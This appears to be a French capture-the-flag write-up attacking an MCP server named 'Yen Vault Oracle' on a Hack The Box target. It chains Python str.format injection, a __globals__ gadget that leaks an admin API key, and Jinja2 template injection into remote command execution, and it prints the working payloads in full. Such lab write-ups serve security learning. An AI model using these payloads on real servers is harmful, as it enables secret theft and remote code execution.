# Writeup — Yen Vault Oracle MCP
Cible: http://154.57.164.65:35892/  (endpoint /mcp)
Surface (docs): 
- Prompts: vault_support_agent, dispute_resolution
- Resources: vault://status, vault://tickets, vault://tickets/{ticket_id}, vault://kb/{article_id}
- Tools: respond_to_ticket, update_ticket_status, set_response_template (STANDARD), publish_kb_article (ADMIN: admin_api_key, article_id, content)
Pistes: SSTI dans templates de réponse ("response mechanisms"); IDOR tickets/kb; escalade vers admin (ADMIN_API_KEY).

### tools/list (schémas)
- respond_to_ticket(ticket_id, template_name, message) -> rend le template configuré
- update_ticket_status(ticket_id, status)
- set_response_template(template_name, template_content) -> placeholders {ticket[field]},{agent[field]},{message},{timestamp},{request_id} = **str.format() => format string injection probable**
- publish_kb_article(admin_api_key, article_id, content) -> ADMIN

### Plan expl
1. Lire source via traversal sur vault://kb/{article_id} (si file-based) pour localiser ADMIN_API_KEY + comprendre .format().
2. Récupérer un ticket_id (vault://tickets).
3. set_response_template avec payload format-string -> respond_to_ticket -> fuite du secret.

### Reco data
- Tickets: TKT-P9X1(Open), TKT-A3F9(Open), TKT-K7B2(In Progress), TKT-R2E5(Resolved), TKT-M4D6(Pending).
- vault://kb/{article_id}: PAS un LFI (décodage puis lookup contrôlé; "article not found").
- Sonde format-string prévue: template = "AG={agent}||TK={ticket}||RID={request_id}||TS={timestamp}" puis respond_to_ticket -> révèle repr/champs.

### Format-string injection OK (respond_to_ticket renvoie le rendu)
- agent=sqlite3.Row, ticket=sqlite3.Row, request_id=UUID str, timestamp=ISO str.
- => pas d'accès globals/env (Row = type C). Mais lecture de TOUTES les colonnes de agent/ticket via {agent[col]}.
- Étape: lire vault://status + ticket détaillé pour connaître les noms de colonnes, puis dumper {agent[api_key]} etc.

### Reco profils
- Agent = Operator Seven / vault_support_7 / Clearance Standard.
- Ticket fields: status,priority,citizen_name,citizen_id,district,account_status,category,subject,created,updated,description.
- Plan: dump ligne agent via {agent[0..3]} + {agent[-4..-1]} (robuste) pour voir api_key/role.

### Piège format-string: indices négatifs = clés string
- {agent[-4]} -> clé "-4" -> sqlite3.Row "No item with that key" (abort total). Utiliser uniquement {agent[0..n]} positifs ou noms de colonnes exacts.
- Agent ~7 colonnes estimées (id, agent_id, name, department, clearance, last_active, api_key?). Dump 0..6.

### Agent row = 6 colonnes (index 6 out of range)
- Probablement pas de colonne api_key dans la ligne agent. Dump 0..5 pour confirmer. Sinon pivot KB (dispute-procedures, escalation-policy, refund-guidelines + guesses) pour clé admin/flag.

### Agent row dumpé (6 col, pas de clé)
0=1(id) 1=vault_support_7 2=Operator Seven 3=Citizen Relations 4=Standard 5=last_active. Pas d'api_key.
Pivot: dump ligne ticket (colonnes internes?) 0..11.

### Ticket row dumpé (TKT-A3F9) = pas de secret
cols: id,ticket_id,citizen_id,agent_id,priority,category,subject,description,status,created(,updated). Données op seulement.
=> format-string n'atteint pas l'ADMIN_API_KEY (Row/str, pas de globals app).
Pivot: lecture KB (vault://kb/{id}) - broken access control? articles: dispute-procedures, escalation-policy, refund-guidelines + guesses.

### SSTI format-string -> os.environ (gadget uuid.UUID)
- Payload: {request_id.__class__.__init__.__globals__[os].environ[KEY]}
- request_id = uuid.UUID (classe pure) -> __globals__ du module uuid -> os accessible -> os.environ.
- 'ADMIN_API_KEY' pas trouvé (nom différent). Dump complet de environ pour voir clé admin + FLAG.

### >>> ADMIN_API_KEY fuité : 1200b8deff72ac552ad398f302d3ab01
- Via {request_id.__class__.__init__.__globals__[sys].modules[mcp_server].ADMIN_API_KEY}
- environ ne contenait pas la clé -> globale du module mcp_server.
- Prochaine étape: publish_kb_article(admin_api_key, ...) = action admin (flag?). Fallback: lire globale FLAG.

### Globals mcp_server
KNOWLEDGE_BASE_DIR='vault_kb' (KB file-based), DB_PATH='db/vault.db', CURRENT_AGENT_ID=1, ADMIN_API_KEY=1200b8deff72ac552ad398f302d3ab01. Pas de FLAG global.
publish_kb_article OK avec la clé -> compromission admin démontrée.
Next: init_storage.__code__.co_consts (article KB seedé caché contenant le flag?).

### Handlers accessibles via globals wrappés
get_kb_article=FunctionResourceTemplate (.fn = fonction), FunctionTool pour les tools. Lire get_kb_article.fn.__code__.co_consts pour la logique LFI.
BASE_PATH=/tmp, KB=vault_kb. Flag probablement fichier (/root/flag.txt comme chall1).

### >>> COMPROMISSION: ADMIN_API_KEY = 1200b8deff72ac552ad398f302d3ab01 (via SSTI)
### publish_kb_article réussi avec la clé -> admin.
### Serveur tombé après dumps (crash/TTL). Flag = probablement fichier.
### Piste: get_kb_article rend le contenu "à l'accès" -> si Jinja2, publier article admin = RCE -> /root/flag.txt.
ADMIN_API_KEY (restart) = c784e1f5e128f3eedcb2552e48a2df92

### >>> KB render = Jinja2 => SSTI RCE !
- publish_kb_article (admin) stocke le contenu, vault://kb/{id} le rend via Jinja2.
- PROBE[{{7*7}}] -> PROBE[49].
- RCE: {{ cycler.__init__.__globals__.__builtins__.__import__('os').popen('CMD').read() }}

### >>>>>> FLAG = HTB{f0rm4tt3d_r3nd3r3d_4ll_th3_w4y}
Chaîne complète :
1. set_response_template + respond_to_ticket = format-string injection (str.format sur sqlite3.Row/uuid.UUID).
2. Gadget: {request_id.__class__.__init__.__globals__[sys].modules[mcp_server].ADMIN_API_KEY} -> fuite ADMIN_API_KEY (régénérée à chaque redémarrage).
3. publish_kb_article (admin) stocke un article; vault://kb/{id} le rend via JINJA2 -> SSTI RCE:
   {{ cycler.__init__.__globals__.__builtins__.__import__('os').popen('CMD').read() }}
4. Shell www -> /readflag (SUID root, -rwsr-sr-x) -> lit /root/flag.txt -> FLAG.
